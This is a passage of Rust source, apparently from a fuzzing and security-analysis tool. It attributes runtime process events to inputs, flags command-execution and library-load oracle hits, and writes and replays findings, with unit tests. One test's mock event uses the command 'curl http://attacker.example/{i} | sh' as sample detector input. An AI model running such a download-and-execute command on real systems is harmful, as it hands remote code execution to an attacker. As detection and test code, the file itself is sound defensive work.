                if let Some(obj) = outcome.run_provenance.as_object_mut() {
                    obj.insert("replayed_pid".to_owned(), json!(replayed_pid));
                }
                Ok(outcome)
            }
        }
    }

    /// Pure evaluation step (no I/O): attribute each session and run the oracle
    /// registry over its events. Deduplicated by oracle signature.
    pub fn evaluate(&self, set: &CollectorSessionSet, root: &str) -> CollectorOutcome {
        self.evaluate_with(set, root, Dedupe::BySignature, &BTreeSet::new())
    }

    fn evaluate_with(
        &self,
        set: &CollectorSessionSet,
        root: &str,
        dedupe: Dedupe,
        skip_rules: &BTreeSet<String>,
    ) -> CollectorOutcome {
        let mut findings = Vec::new();
        let mut seen: BTreeSet<String> = BTreeSet::new();
        let mut run_fidelity = runtime_collector::schema::Fidelity::default();
        let mut tree_scope: BTreeSet<u32> = BTreeSet::new();
        let mut run_observed: BTreeSet<String> = BTreeSet::new();

        for session in &set.sessions {
            run_fidelity.merge(&session.fidelity);
            let session_jsonl = session_to_jsonl(session);
            let attributed = attribute(session, self.window_ms);
            for pid in &attributed.tree_pids {
                tree_scope.insert(*pid);
            }
            // The classes that actually FIRED this session (AC7: observed, kept
            // distinct from the backend's declared coverage in provenance).
            let observed = observed_classes(session);
            run_observed.extend(observed.iter().cloned());
            let provenance = CollectorProvenance::from_attributed(
                self.backend(),
                &attributed,
                self.window_ms,
                observed,
                session.fidelity.clone(),
            );

            for ev in attributed.attributed.iter().copied() {
                let Some(oracle_ev) = runtime_collector::to_oracle_event(ev, root) else {
                    continue;
                };
                for oracle in ORACLE_REGISTRY.iter() {
                    let Some(hit) = oracle.evaluate(&oracle_ev) else {
                        continue;
                    };
                    if skip_rules.contains(&hit.rule_id) {
                        continue;
                    }
                    let signature = crate::runtime_oracles::oracle_signature(&hit);
                    let key = match dedupe {
                        Dedupe::BySignature => signature.clone(),
                        Dedupe::BySite => {
                            format!("{}|{}|{}", hit.rule_id, hit.oracle_name, hit.api)
                        }
                    };
                    if !seen.insert(key) {
                        continue;
                    }
                    findings.push(CollectorFinding {
                        hit,
                        signature,
                        provenance: provenance.clone(),
                        root: root.to_owned(),
                        attributing_event: serde_json::to_value(ev).unwrap_or(Value::Null),
                        process_tree: attributed.tree_pids.iter().copied().collect(),
                        session_jsonl: session_jsonl.clone(),
                    });
                }
            }
        }

        let run_provenance = json!({
            "mode": self.source_label(),
            "active": true,
            // The collector actually observed this run (events were collected and
            // evaluated). Contrast `not_observed`, where a resolved collector could
            // not observe at all and must never be read as a clean assurance (AC6).
            "observed": true,
            "backend": {
                "name": self.backend.name,
                "version": self.backend.version,
                "hash": self.backend.hash,
            },
            "window_ms": self.window_ms,
            "process_tree_scope": tree_scope.into_iter().collect::<Vec<_>>(),
            // AC7: declared backend coverage vs the subset that fired this run.
            "supported_event_classes": self.backend.supported_event_classes.clone(),
            "observed_event_classes": run_observed.into_iter().collect::<Vec<_>>(),
            "clean_assurance": set.clean_assurance_ok(),
            "fidelity": {
                "lost": run_fidelity.lost,
                "permission_denied": run_fidelity.permission_denied,
                "unsupported_fields": run_fidelity.unsupported_fields,
            },
        });

        CollectorOutcome {
            findings,
            run_provenance,
        }
    }

    /// Provenance for a *resolved-but-not-observed* collector run: the provider
    /// was active (successfully resolved) but could not actually observe this run,
    /// so there is no event stream to evaluate. The Linux runtrace built-in hits
    /// this when it relies on the fuzz loop's shim log and the loop did not arm the
    /// shim (`--runtime-oracles off`): the shim never ran, so nothing was observed.
    ///
    /// Such a run is recorded DEGRADED — `observed: false`, `clean_assurance:
    /// false`, with the reason captured as a fidelity limitation — and never
    /// presents crash-only coverage as a clean collector assurance (#60 AC6). It
    /// yields no findings (there was nothing to evaluate).
    pub fn not_observed(&self, reason: impl Into<String>) -> CollectorOutcome {
        let reason = reason.into();
        let run_provenance = json!({
            "mode": self.source_label(),
            "active": true,
            "observed": false,
            "backend": {
                "name": self.backend.name,
                "version": self.backend.version,
                "hash": self.backend.hash,
            },
            "window_ms": self.window_ms,
            "process_tree_scope": Vec::<u32>::new(),
            "supported_event_classes": self.backend.supported_event_classes.clone(),
            "observed_event_classes": Vec::<String>::new(),
            // Nothing was observed: a clean assurance is impossible, not merely
            // absent. The reason is recorded as an unsupported-observation signal.
            "clean_assurance": false,
            "fidelity": {
                "lost": 0,
                "permission_denied": false,
                "unsupported_fields": [reason],
            },
        });
        CollectorOutcome {
            findings: Vec::new(),
            run_provenance,
        }
    }
}

/// Run-manifest provenance when the collector is inactive (off, or no built-in
/// provider on this platform), so a crash-only run is distinguishable from an
/// observed one.
pub fn inactive_run_provenance(spec: &CollectorSpec) -> Value {
    json!({
        "mode": match spec {
            CollectorSpec::Off => "none",
            CollectorSpec::Auto => "auto",
            CollectorSpec::Sidecar(_) => "sidecar",
        },
        "active": false,
    })
}

/// Serialize a session back to JSONL for stored evidence.
fn session_to_jsonl(session: &CollectorSession) -> String {
    let mut out = String::new();
    for ev in &session.events {
        out.push_str(&ev.to_jsonl_line());
        out.push('\n');
    }
    out
}

/// The distinct event classes observed in a session (the classes the provider
/// demonstrably emitted), for provenance.
fn observed_classes(session: &CollectorSession) -> Vec<String> {
    let mut classes: BTreeSet<String> = BTreeSet::new();
    for ev in &session.events {
        classes.insert(ev.kind.as_str().to_owned());
    }
    classes.into_iter().collect()
}

/// Build the `collector` provenance block embedded in a finding. `observation`
/// records the (limited) scope the collector actually watched, so a reviewer never
/// reads a single-testcase replay as whole-campaign coverage (#76).
fn collector_block(
    finding: &CollectorFinding,
    observation: ObservationMode,
    evidence: &str,
) -> Value {
    json!({
        "provenance": finding.provenance,
        "root": finding.root,
        "evidence": evidence,
        "attributing_event": finding.attributing_event,
        "process_tree": finding.process_tree,
        "clean_assurance": observation != ObservationMode::Aggregate
            && finding.provenance.clean_assurance_ok(),
        "observation": observation.label(),
        "coverage": observation.coverage(),
    })
}

/// Name of the stored collector-session evidence file next to a finding.
pub const EVIDENCE_FILE: &str = "collector_session.jsonl";

/// Where finding `finding` (in `finding_dir`) keeps its session evidence:
/// `paths.collector_evidence`, relative to the finding, else
/// [`EVIDENCE_FILE`] beside it.
fn evidence_path(finding_dir: &Path, finding: &Value) -> PathBuf {
    let relative = finding
        .pointer("/paths/collector_evidence")
        .and_then(Value::as_str)
        .unwrap_or(EVIDENCE_FILE);
    finding_dir.join(relative)
}

/// Allocate the next collector finding id (`COL-NNNN`) in `findings_dir`. A
/// dedicated prefix keeps collector findings from colliding with a lane's own id
/// scheme (crash `BF-` / source `F-`).
pub fn next_collector_finding_id(findings_dir: &Path) -> anyhow::Result<String> {
    let mut max_id = 0usize;
    if findings_dir.is_dir() {
        for entry in std::fs::read_dir(findings_dir)
            .with_context(|| format!("read {}", findings_dir.display()))?
        {
            let entry = entry?;
            if let Some(name) = entry.file_name().to_str() {
                if let Some(n) = name
                    .strip_prefix("COL-")
                    .and_then(|v| v.parse::<usize>().ok())
                {
                    max_id = max_id.max(n);
                }
            }
        }
    }
    Ok(format!("COL-{next:04}", next = max_id + 1))
}

/// Write a collector-sourced `binary_semantic` finding to `dir`, reusing the
/// semantic finding shape (#59) and adding the `collector` provenance block plus
/// the stored session evidence used for deterministic replay.
///
/// `target` is the lane-specific command/target descriptor (binary path + argv,
/// or harness identity) spliced into the finding so a reviewer can see what ran.
pub fn write_finding(
    dir: &Path,
    id: &str,
    target: Value,
    finding: &CollectorFinding,
    input: &[u8],
    observation: ObservationMode,
) -> anyhow::Result<()> {
    write_finding_with_evidence(dir, id, target, finding, input, observation, None)
}

/// [`write_finding`], with the session evidence in `shared_evidence` (a path
/// relative to `dir`) instead of a copy beside the finding: a campaign's
/// aggregate session is written once for all its findings.
pub fn write_finding_with_evidence(
    dir: &Path,
    id: &str,
    target: Value,
    finding: &CollectorFinding,
    input: &[u8],
    observation: ObservationMode,
    shared_evidence: Option<&str>,
) -> anyhow::Result<()> {
    std::fs::create_dir_all(dir).with_context(|| format!("create {}", dir.display()))?;
    std::fs::write(dir.join("testcase.bin"), input)
        .with_context(|| format!("write {}", dir.join("testcase.bin").display()))?;
    let evidence_file = match shared_evidence {
        Some(path) => path.to_owned(),
        None => {
            std::fs::write(dir.join(EVIDENCE_FILE), finding.session_jsonl.as_bytes())
                .with_context(|| format!("write {}", dir.join(EVIDENCE_FILE).display()))?;
            EVIDENCE_FILE.to_owned()
        }
    };
    // An aggregate observation saw the whole campaign at once, not this
    // finding's input: it is no high-confidence or clean assurance.
    let aggregate = observation == ObservationMode::Aggregate;

    let evidence: serde_json::Map<String, Value> = finding
        .hit
        .evidence
        .iter()
        .map(|e| (e.key.clone(), Value::String(e.value.clone())))
        .collect();

    let doc = json!({
        "id": id,
        "kind": "binary_semantic",
        "rule_id": finding.hit.rule_id,
        "classification": "oracle_hit",
        "confirmation": "collector",
        "severity": "high",
        "confidence": if aggregate { "medium" } else { "high" },
        "message": finding.hit.message,
        "target": target,
        "input": {
            "bytes": input.len(),
            "testcase": "testcase.bin"
        },
        "oracle": {
            "name": finding.hit.oracle_name,
            "category": finding.hit.category,
            "api": finding.hit.api,
            "message": finding.hit.message,
            "evidence": evidence,
            "signature": finding.signature
        },
        "collector": collector_block(finding, observation, &evidence_file),
        "paths": {
            "testcase": "testcase.bin",
            "collector_evidence": evidence_file
        },
        "triage": {
            "replay": format!("bhf replay {id}")
        }
    });
    std::fs::write(dir.join("finding.json"), serde_json::to_vec_pretty(&doc)?)
        .with_context(|| format!("write {}", dir.join("finding.json").display()))?;
    Ok(())
}

/// A finding is collector-sourced when its `finding.json` carries a `collector`
/// provenance block. Replay/minimize route on this independently of the harness,
/// since a collector finding reproduces from its stored evidence, not a re-run.
pub fn is_collector_finding(finding_dir: &Path) -> bool {
    std::fs::read(finding_dir.join("finding.json"))
        .ok()
        .and_then(|bytes| serde_json::from_slice::<Value>(&bytes).ok())
        .map(|v| {
            v.get("collector").is_some()
                && v.get("kind").and_then(Value::as_str) == Some("binary_semantic")
        })
        .unwrap_or(false)
}

/// Re-evaluate the oracle registry over a finding's stored collector evidence and
/// return every oracle signature it reproduces, plus the attributed sessions (for
/// surfacing the process tree).
fn replayed_signatures(finding: &Value, evidence: &str, root: &str, window_ms: u64) -> Vec<String> {
    let set = CollectorSessionSet::from_jsonl(evidence);
    let mut sigs = Vec::new();
    for session in &set.sessions {
        let attributed = attribute(session, window_ms);
        for ev in attributed.attributed.iter().copied() {
            if let Some(oracle_ev) = runtime_collector::to_oracle_event(ev, root) {
                for oracle in ORACLE_REGISTRY.iter() {
                    if let Some(hit) = oracle.evaluate(&oracle_ev) {
                        sigs.push(crate::runtime_oracles::oracle_signature(&hit));
                    }
                }
            }
        }
    }
    let _ = finding;
    sigs
}

fn finding_root(finding: &Value) -> String {
    finding
        .pointer("/collector/root")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_owned()
}

fn finding_window_ms(finding: &Value) -> u64 {
    finding
        .pointer("/collector/provenance/observation_window_ms")
        .and_then(Value::as_u64)
        .unwrap_or(DEFAULT_WINDOW_MS)
}

/// Replay a collector-sourced finding deterministically from its stored evidence:
/// re-run the oracle evaluation over the recorded `CollectorSession` and confirm
/// the SAME oracle signature fires, surfacing the attributing event and the
/// descendant process tree so the attribution can be audited. A live collector is
/// not re-run (live process trees are non-deterministic and out of replay scope).
pub(crate) fn replay_collector_outcome(
    finding_dir: &Path,
) -> Result<crate::replay::LaneReplay, String> {
    let (matched, want, details) =
        replay_collector_finding_inner(finding_dir).map_err(|error| format!("{error:#}"))?;
    // A finding of the campaign-aggregate view has no input: its evidence
    // re-evaluates, but no input of it was replayed.
    let unverified = matched && finding_has_no_input(finding_dir);
    Ok(crate::replay::LaneReplay {
        lane: "collector",
        matched,
        unverified,
        status_line: if unverified {
            "UNVERIFIED collector finding has no input to replay; its stored evidence still \
             produces the signature"
                .to_owned()
        } else if matched {
            "MATCH".to_owned()
        } else {
            "MISMATCH collector semantic signature not reproduced from evidence".to_owned()
        },
        compared: format!("oracle signature {want}, re-evaluated over the stored evidence"),
        differences: if matched {
            Vec::new()
        } else {
            vec![format!(
                "oracle signature: recorded {want}, not produced from the stored evidence"
            )]
        },
        details,
        history: "replay",
        ..Default::default()
    })
}

/// Whether collector finding `finding_dir` was recorded with no input (the
/// campaign-aggregate view, which observed no one testcase).
fn finding_has_no_input(finding_dir: &Path) -> bool {
    let recorded = read_finding_json(finding_dir)
        .ok()
        .and_then(|raw| raw.pointer("/input/bytes").and_then(Value::as_u64));
    let testcase = std::fs::metadata(finding_dir.join("testcase.bin")).map(|meta| meta.len());
    recorded == Some(0) || matches!(testcase, Ok(0) | Err(_))
}

/// `bhf replay` of a collector finding with the default output.
#[cfg(test)]
pub fn replay_collector_finding(finding_dir: &Path) -> i32 {
    crate::replay::finish_lane(
        finding_dir,
        replay_collector_outcome(finding_dir),
        crate::replay::OutputMode::default(),
    )
}

/// Whether the stored evidence still produces the recorded oracle signature,
/// that signature, and the attributing event and descendant process tree for
/// the summary.
fn replay_collector_finding_inner(
    finding_dir: &Path,
) -> anyhow::Result<(bool, String, Vec<crate::replay::Detail>)> {
    let finding = read_finding_json(finding_dir)?;
    let want = finding
        .pointer("/oracle/signature")
        .and_then(Value::as_str)
        .ok_or_else(|| anyhow!("collector finding is missing oracle.signature"))?
        .to_owned();
    let evidence_path = evidence_path(finding_dir, &finding);
    let evidence = std::fs::read_to_string(&evidence_path)
        .with_context(|| format!("read collector evidence {}", evidence_path.display()))?;
    let root = finding_root(&finding);
    let window_ms = finding_window_ms(&finding);
    let sigs = replayed_signatures(&finding, &evidence, &root, window_ms);

    // Surface the attributing event + descendant process tree for the auditor.
    let mut details = Vec::new();
    if let Some(ev) = finding.pointer("/collector/attributing_event") {
        if !ev.is_null() {
            details.push(crate::replay::Detail::new(
                "event",
                format!(
                    "attributing event {}",
                    serde_json::to_string(ev).unwrap_or_default()
                ),
            ));
        }
    }
    if let Some(tree) = finding.pointer("/collector/process_tree") {
        details.push(crate::replay::Detail::new(
            "processes",
            format!("descendant process tree {tree}"),
        ));
    }
    let matched = sigs.iter().any(|s| s == &want);
    Ok((matched, want, details))
}

/// Minimize a collector-sourced finding. The stored evidence is captured by the
/// provider independently of the testcase bytes, so there is nothing to reduce
/// under deterministic replay: re-confirm the finding still reproduces from its
/// evidence and leave the reproducer unchanged (an honest no-op rather than a
/// misleading zero-byte "minimum").
pub fn minimize_collector_finding(finding_dir: &Path) -> anyhow::Result<CollectorMinimizeSummary> {
    let finding = read_finding_json(finding_dir)?;
    let want = finding
        .pointer("/oracle/signature")
        .and_then(Value::as_str)
        .ok_or_else(|| anyhow!("collector finding is missing oracle.signature"))?
        .to_owned();
    let evidence = std::fs::read_to_string(evidence_path(finding_dir, &finding))
        .with_context(|| "read collector evidence")?;
    let root = finding_root(&finding);
    let window_ms = finding_window_ms(&finding);
    let reproduced = replayed_signatures(&finding, &evidence, &root, window_ms)
        .iter()
        .any(|s| s == &want);
    if !reproduced {
        return Err(anyhow!(
            "collector finding no longer reproduces from its stored evidence; refusing to minimize"
        ));
    }
    let original_len = std::fs::read(finding_dir.join("testcase.bin"))
        .map(|b| b.len())
        .unwrap_or(0);
    Ok(CollectorMinimizeSummary {
        original_len,
        reduced: false,
    })
}

/// Summary of a collector-finding minimize attempt.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CollectorMinimizeSummary {
    pub original_len: usize,
    pub reduced: bool,
}

fn read_finding_json(finding_dir: &Path) -> anyhow::Result<Value> {
    let path = finding_dir.join("finding.json");
    serde_json::from_slice(
        &std::fs::read(&path).with_context(|| format!("read {}", path.display()))?,
    )
    .with_context(|| format!("parse {}", path.display()))
}

#[cfg(test)]
mod tests {
    use super::*;
    use runtime_collector::mock::MockCollector;
    use runtime_collector::{Collector, CollectorContext};

    /// The wait for a replayed target or the collector ends when it exits.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_bounded_wait_blocks_until_the_child_exits() {
        let mut child = std::process::Command::new("sh")
            .args(["-c", "sleep 0.4; exit 3"])
            .spawn()
            .unwrap();
        let waits = crate::test_support::waits_during(|| {
            let status = wait_child_until(&mut child, Instant::now() + Duration::from_secs(20));
            assert_eq!(status.and_then(|status| status.code()), Some(3));
        });
        assert!(waits <= 4, "a 400 ms child took {waits} waits");
    }

    /// #247: replays are deduplicated by content and bounded, with the count
    /// left out recorded.
    #[test]
    fn the_replay_set_keeps_each_input_once_and_counts_what_it_drops() {
        let candidates = (0..MAX_REPLAYS + 3)
            .map(|i| ReplayTestcase::new(format!("in-{i}"), vec![i as u8]))
            .chain([ReplayTestcase::new("again", vec![0])]);
        let (kept, dropped) = bounded_replay_set(candidates);
        assert_eq!(kept.len(), MAX_REPLAYS);
        assert_eq!(kept[0].testcase, "in-0");
        assert_eq!(dropped, 3, "the repeat of in-0 is not counted as dropped");
    }

    /// #247: a run is observed when any replay was, clean only when every
    /// replay was observed clean, and a finding seen by two replays is written
    /// once, with the first input.
    #[test]
    fn merged_replays_are_clean_only_when_every_replay_was() {
        let resolved = mock_resolved(DEFAULT_WINDOW_MS);
        let observed = |pid: u64| {
            let mut outcome = resolved.evaluate(&CollectorSessionSet::default(), "/r");
            outcome.run_provenance["replayed_pid"] = json!(pid);
            outcome.run_provenance["clean_assurance"] = json!(true);
            outcome
        };
        let a = ReplayTestcase::new("a", b"a".to_vec());
        let b = ReplayTestcase::new("b", b"b".to_vec());
        let merged = merge_replays(
            vec![(a.clone(), observed(11)), (b.clone(), observed(12))],
            0,
        );
        let p = &merged.run_provenance;
        assert_eq!(p["observed"], true);
        assert_eq!(p["clean_assurance"], true);
        assert_eq!(p["replays"][1]["replayed_pid"], 12);
        assert!(p.get("replayed_pid").is_none(), "{p}");

        let merged = merge_replays(
            vec![
                (a.clone(), observed(11)),
                (
                    b.clone(),
                    resolved.not_observed("collector_capture_timeout"),
                ),
            ],
            2,
        );
        let p = &merged.run_provenance;
        assert_eq!(p["observed"], true);
        assert_eq!(p["clean_assurance"], false, "{p}");
        assert_eq!(p["replays_dropped"], 2);
        assert_eq!(p["replays"][1]["reason"][0], "collector_capture_timeout");
        assert_eq!(
            p["fidelity"]["unsupported_fields"][0],
            "collector_capture_timeout"
        );

        let merged = merge_replays(Vec::new(), 0);
        assert_eq!(merged.run_provenance["clean_assurance"], false);
    }

    fn mock_resolved(window_ms: u64) -> ResolvedCollector {
        ResolvedCollector {
            source: CollectorSource::Sidecar(PathBuf::from("mock")),
            window_ms,
            backend: BackendInfo::new("mock", "test", "deadbeef"),
        }
    }

    /// A runtrace-shaped resolved collector (sidecar source, but a backend that
    /// declares the runtrace coverage) for exercising provenance class reporting.
    fn declaring_resolved(window_ms: u64) -> ResolvedCollector {
        ResolvedCollector {
            source: CollectorSource::Sidecar(PathBuf::from("mock")),
            window_ms,
            backend: BackendInfo::new("mock", "test", "deadbeef")
                .with_supported_classes(RUNTRACE_SUPPORTED_CLASSES.iter().copied()),
        }
    }

    fn sessions(mock: &MockCollector, testcase: &str, worker: u32) -> CollectorSessionSet {
        let ctx = CollectorContext::new(testcase, worker, "/srv/sandbox", 250);
        CollectorSessionSet::from_jsonl(&mock.observe(&ctx).unwrap())
    }

    #[test]
    fn parses_collector_spec_variants() {
        assert_eq!(parse_collector_spec("none").unwrap(), CollectorSpec::Off);
        assert_eq!(parse_collector_spec("off").unwrap(), CollectorSpec::Off);
        assert_eq!(parse_collector_spec("auto").unwrap(), CollectorSpec::Auto);
        assert_eq!(
            parse_collector_spec("/opt/probe").unwrap(),
            CollectorSpec::Sidecar(PathBuf::from("/opt/probe"))
        );
    }

    #[test]
    fn off_spec_resolves_to_inactive() {
        assert!(resolve(&CollectorSpec::Off, 250).unwrap().is_none());
    }

    #[test]
    fn three_positive_classes_each_emit_a_finding_without_a_crash() {
        let collector = mock_resolved(250);
        let mut set = sessions(&MockCollector::process_exec(), "tc", 0);
        set.sessions
            .extend(sessions(&MockCollector::path_control(), "tc", 1).sessions);
        set.sessions
            .extend(sessions(&MockCollector::controlled_library_load(), "tc", 2).sessions);
        let outcome = collector.evaluate(&set, "/srv/sandbox");
        let rules: BTreeSet<String> = outcome
            .findings
            .iter()
            .map(|f| f.hit.rule_id.clone())
            .collect();
        assert!(rules.contains("BHF-431"), "process-exec finding: {rules:?}");
        assert!(rules.contains("BHF-405"), "path-control finding: {rules:?}");
        assert!(
            rules.contains("BHF-435"),
            "controlled-library-load finding: {rules:?}"
        );
    }

    /// A campaign's fuzzed `system()` runs a different command for each input:
    /// the aggregate view gives one finding for the sink, not one per command,
    /// and none for a rule the oracle lane already wrote.
    #[test]
    fn an_aggregate_campaign_gives_one_finding_per_sink() {
        let mut mock = MockCollector::new(1000, "/srv/sandbox/target");
        for i in 0..4u32 {
            mock = mock.with_effect(runtime_collector::mock::MockEffect {
                kind: runtime_collector::schema::EventKind::ShellExecute,
                pid: 1001 + i,
                parent: Some(1000),
                ancestor: Some(1000),
                image: Some("/bin/sh".into()),
                path: None,
                args: vec![
                    "-c".into(),
                    format!("curl http://attacker.example/{i} | sh"),
                ],
                verb: Some("exec".into()),
                address: None,
                input_derived: true,
                taint_offset: Some(0),
                ts_offset: 1.0 + f64::from(i),
            });
        }
        let collector = mock_resolved(250);
        let set = sessions(&mock, "campaign-aggregate", 0);
        let commands = |outcome: &CollectorOutcome| {
            outcome
                .findings
                .iter()
                .filter(|f| f.hit.rule_id == "BHF-431")
                .count()
        };
        assert!(commands(&collector.evaluate(&set, "/srv/sandbox")) > 1);
        let aggregate =
            collector.evaluate_with(&set, "/srv/sandbox", Dedupe::BySite, &BTreeSet::new());
        assert_eq!(commands(&aggregate), 1);
        let oracle_lane = BTreeSet::from(["BHF-431".to_owned()]);
        let skipped = collector.evaluate_with(&set, "/srv/sandbox", Dedupe::BySite, &oracle_lane);
        assert_eq!(commands(&skipped), 0);
    }

    /// An aggregate finding is no high-confidence or clean assurance, and its
    /// session evidence is the campaign's shared file, which replay reads.
    #[test]
    fn an_aggregate_finding_is_medium_confidence_with_shared_evidence() {
        let collector = mock_resolved(250);
        let set = sessions(&MockCollector::process_exec(), "campaign-aggregate", 0);
        let outcome =
            collector.evaluate_with(&set, "/srv/sandbox", Dedupe::BySite, &BTreeSet::new());
        let finding = &outcome.findings[0];
        let tmp = tempfile::tempdir().unwrap();
        let findings = tmp.path().join("results/findings");
        let shared = tmp.path().join("results/collector/aggregate.jsonl");
        std::fs::create_dir_all(shared.parent().unwrap()).unwrap();
        std::fs::write(&shared, finding.session_jsonl.as_bytes()).unwrap();
        let dir = findings.join("COL-0001");
        write_finding_with_evidence(
            &dir,
            "COL-0001",
            json!({"kind": "harness"}),
            finding,
            &[],
            ObservationMode::Aggregate,
            Some("../../collector/aggregate.jsonl"),
        )
        .unwrap();
        let raw = read_finding_json(&dir).unwrap();
        assert_eq!(raw["confidence"], "medium");
        assert_eq!(raw["collector"]["clean_assurance"], false);
        assert!(
            !dir.join(EVIDENCE_FILE).exists(),
            "the session is written once"
        );
        assert_eq!(
            evidence_path(&dir, &raw),
            dir.join("../../collector/aggregate.jsonl")
        );
        let (matched, _, _) = replay_collector_finding_inner(&dir).unwrap();
        assert!(matched, "replay reads the shared evidence");
    }

    /// A finding with no input (the campaign-aggregate view's) replays as
    /// UNVERIFIED, exit 4: its evidence re-evaluates, but no input of it ran.
    /// One with an input still replays as MATCH.
    #[test]
    fn a_finding_without_an_input_replays_as_unverified() {
        let collector = mock_resolved(250);
        let set = sessions(&MockCollector::process_exec(), "tc", 0);
        let finding = &collector.evaluate(&set, "/srv/sandbox").findings[0];
        let tmp = tempfile::tempdir().unwrap();
        let without = tmp.path().join("COL-0001");
        write_finding(
            &without,
            "COL-0001",
            json!({"kind": "harness"}),
            finding,
            &[],
            ObservationMode::Aggregate,
        )
        .unwrap();
        assert_eq!(replay_collector_finding(&without), 4);
        let with = tmp.path().join("COL-0002");
        write_finding(
            &with,
            "COL-0002",
            json!({"kind": "binary"}),
            finding,
            b"payload",
            ObservationMode::Replay,
        )
        .unwrap();
        assert_eq!(replay_collector_finding(&with), 0);
    }

    #[test]
    fn fixed_constants_produce_no_taint_confirmed_finding() {
        let collector = mock_resolved(250);
        let set = sessions(&MockCollector::fixed_constants(), "tc", 0);
        let outcome = collector.evaluate(&set, "/srv/sandbox");
        for taint_rule in ["BHF-431", "BHF-405", "BHF-435"] {
            assert!(
                !outcome.findings.iter().any(|f| f.hit.rule_id == taint_rule),
                "a fixed constant must never be taint-confirmed, but {taint_rule} fired"
            );
        }
    }

    #[test]
    fn lossy_run_provenance_refuses_clean_assurance() {
        let collector = mock_resolved(250);
        let mock =
            MockCollector::process_exec().with_fidelity(runtime_collector::schema::Fidelity {
                lost: 2,
                permission_denied: true,
                unsupported_fields: vec!["process.token".into()],
            });
        let set = sessions(&mock, "tc", 0);
        let outcome = collector.evaluate(&set, "/srv/sandbox");
        assert_eq!(
            outcome.run_provenance.pointer("/clean_assurance"),
            Some(&Value::Bool(false)),
            "a lossy run must not be reported clean"
        );
        // The per-finding provenance also refuses the clean claim.
        assert!(outcome
            .findings
            .iter()
            .all(|f| !f.provenance.clean_assurance_ok()));
    }

    #[test]
    fn not_observed_run_is_degraded_never_clean() {
        // #60 AC6: a resolved collector that could not observe (shim not armed)
        // must record a degraded, not-observed run — never a clean assurance over
        // an unobserved stream — and emit no findings.
        let collector = declaring_resolved(250);
        let outcome = collector.not_observed("runtime_shim_not_armed");
        assert!(
            outcome.findings.is_empty(),
            "no findings without observation"
        );
        assert_eq!(
            outcome.run_provenance.pointer("/active"),
            Some(&Value::Bool(true)),
            "the collector was resolved/active"
        );
        assert_eq!(
            outcome.run_provenance.pointer("/observed"),
            Some(&Value::Bool(false)),
            "but it observed nothing"
        );
        assert_eq!(
            outcome.run_provenance.pointer("/clean_assurance"),
            Some(&Value::Bool(false)),
            "an unobserved run must never be reported clean"
        );
        let unsupported = outcome
            .run_provenance
            .pointer("/fidelity/unsupported_fields")
            .and_then(Value::as_array)
            .expect("unsupported_fields present");
        assert!(
            unsupported
                .iter()
                .any(|v| v.as_str() == Some("runtime_shim_not_armed")),
            "the not-observed reason is recorded as a fidelity limitation"
        );
        // Declared backend coverage is still reported even with nothing observed.
        assert_eq!(
            outcome
                .run_provenance
                .pointer("/supported_event_classes")
                .and_then(Value::as_array)
                .map(Vec::len),
            Some(RUNTRACE_SUPPORTED_CLASSES.len())
        );
        assert_eq!(
            outcome
                .run_provenance
                .pointer("/observed_event_classes")
                .and_then(Value::as_array)
                .map(Vec::len),
            Some(0)
        );
    }

    #[test]
    fn run_provenance_separates_declared_coverage_from_observed_classes() {
        // #60 AC7: supported_event_classes is the backend's declared coverage;
        // observed_event_classes is the subset that fired this run.
        let collector = declaring_resolved(250);
        let set = sessions(&MockCollector::process_exec(), "tc", 0);
        let outcome = collector.evaluate(&set, "/srv/sandbox");

        let supported: Vec<String> = outcome
            .run_provenance
            .pointer("/supported_event_classes")
            .and_then(Value::as_array)
            .unwrap()
            .iter()
            .filter_map(|v| v.as_str().map(str::to_owned))
            .collect();
        let observed: Vec<String> = outcome
            .run_provenance
            .pointer("/observed_event_classes")
            .and_then(Value::as_array)
            .unwrap()
            .iter()
            .filter_map(|v| v.as_str().map(str::to_owned))
            .collect();

        assert_eq!(
            supported,
            RUNTRACE_SUPPORTED_CLASSES
                .iter()
                .map(|s| s.to_string())
                .collect::<Vec<_>>(),
            "supported = backend-declared coverage, verbatim"
        );
        // observed = what the mock actually emitted this run (process_create
        // boundaries + a shell_execute effect) — reported verbatim, NOT clamped to
        // the declared set, and distinct from it.
        assert!(observed.contains(&"shell_execute".to_owned()));
        assert_ne!(observed, supported, "declared coverage != this run's hits");
        // The per-finding provenance carries the same declared coverage.
        for f in &outcome.findings {
            assert_eq!(f.provenance.supported_event_classes, supported);
        }
    }

    #[test]
    fn replay_reproduces_finding_from_stored_evidence() {
        let dir = crate::test_support::TestDir::new("collector-replay");
        let collector = mock_resolved(250);
        let set = sessions(&MockCollector::path_control(), "tc", 0);
        let outcome = collector.evaluate(&set, "/srv/sandbox");
        let finding = &outcome.findings[0];
        write_finding(
            &dir,
            "BF-0001",
            json!({"kind": "test"}),
            finding,
            b"seed",
            ObservationMode::Replay,
        )
        .unwrap();

        assert!(is_collector_finding(&dir));
        // Deterministic replay from stored evidence reproduces the signature.
        assert_eq!(replay_collector_finding(&dir), 0);

        // Tamper with the stored signature: replay must MISMATCH, never falsely MATCH.
        let path = dir.join("finding.json");
        let mut doc: Value = serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
        doc["oracle"]["signature"] = json!("oracle:BHF-000:nope:none");
        std::fs::write(&path, serde_json::to_vec_pretty(&doc).unwrap()).unwrap();
        assert_eq!(replay_collector_finding(&dir), 3);

        let _ = std::fs::remove_dir_all(&dir);
    }

    fn unique_dir(tag: &str) -> crate::test_support::TestDir {
        crate::test_support::TestDir::new(&format!("select-replay-{tag}"))
    }

    /// Write a crash finding dir with a `testcase.bin` and a `finding.json` whose
    /// recorded target binary path is `harness`, so selection can scope it.
    fn write_crash_finding(work: &Path, id: &str, harness: &str, input: &[u8]) {
        let dir = corpus::layout::findings_dir(work).join(id);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("testcase.bin"), input).unwrap();
        std::fs::write(
            dir.join("finding.json"),
            serde_json::to_vec(&json!({ "target": { "binary": { "path": harness } } })).unwrap(),
        )
        .unwrap();
    }

    fn select_replay_testcase(work: &Path, harness_id: &str) -> Option<ReplayTestcase> {
        retained_replay_testcases(work, harness_id)
            .into_iter()
            .next()
    }

    #[test]
    fn select_replay_prefers_crash_finding_then_corpus_then_none() {
        let work = unique_dir("sel");
        let hid = "harness-x";

        // Nothing retained yet: the caller must degrade, not replay a synthetic id.
        assert_eq!(select_replay_testcase(&work, hid), None);

